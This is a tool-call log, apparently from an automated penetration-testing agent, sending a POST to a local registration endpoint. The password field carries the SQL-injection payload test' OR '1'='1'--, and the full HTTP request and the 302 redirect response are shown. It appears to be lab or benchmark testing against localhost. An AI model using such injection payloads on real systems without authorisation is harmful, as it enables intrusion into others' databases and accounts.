# Tool Call Report: do_http_request

## Basic Info

- **Tool**: do_http_request
- **Task**: 1-1-2
- **Call ID**: 3ETWm8PU6Nvh8Qq6W6bPvpqMlpm

## Parameters

### Raw AI Response

(not available - preset params mode)

### Parsed Parameters (YAML)

``````````yaml
content-type: application/x-www-form-urlencoded
https: auto
keyword: error
method: POST
post-params: username=sqli_test_pwd&password=test' OR '1'='1'-- &first_name=Test&last_name=User&email=test@test.com
redirect-times: 0
show-request: "yes"
timeout: 15
url: http://127.0.0.1:32834/register
``````````

## Execution Result

(empty)

## STDOUT

``````````
[info] mode: URL (POST http://127.0.0.1:32834/register)
[info] request packet (364 bytes):
POST /register HTTP/1.1
Host: 127.0.0.1:32834
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/83.0.4103.116 Safari/537.36
Content-Type: application/x-www-form-urlencoded
Content-Length: 115

username=sqli_test_pwd&password=test%27+OR+%271%27%3D%271%27--&first_name=Test&last_name=User&email=test%40test.com
[info] remote 127.0.0.1:32834 is open
[info] dns: 270ns, connect: 233.771µs, server: 3.18638ms, total: 14.197369ms
[info] response: HTTP/1.1 302 FOUND (body size: 199)
[info] request packet [size:364] saved to /home/djx/yakit-projects/temp/http-request-1166434083.txt
[info] response packet [size:582] saved to /home/djx/yakit-projects/temp/http-response-2216601215.txt
[info] response packet (582 bytes):
HTTP/1.1 302 FOUND
Server: Werkzeug/3.0.6 Python/3.8.20
Date: Sun, 31 May 2026 04:53:16 GMT
Content-Type: text/html; charset=utf-8
Location: /login
Vary: Cookie
Set-Cookie: session=eyJfZmxhc2hlcyI6W3siIHQiOlsibWVzc2FnZSIsIlJlZ2lzdHJhdGlvbiBzdWNjZXNzZnVsISBQbGVhc2UgbG9naW4uIl19XX0.ahu-vA.211wO5mwA2KqcIM-aheAVaOG4fA; HttpOnly; Path=/
Connection: close
Content-Length: 199

<!doctype html>
<html lang=en>
<title>Redirecting...</title>
<h1>Redirecting...</h1>
<p>You should be redirected automatically to the target URL: <a href="/login">/login</a>. If not, click the link.

[info] searching keyword pattern: error
``````````

## STDERR

(empty)
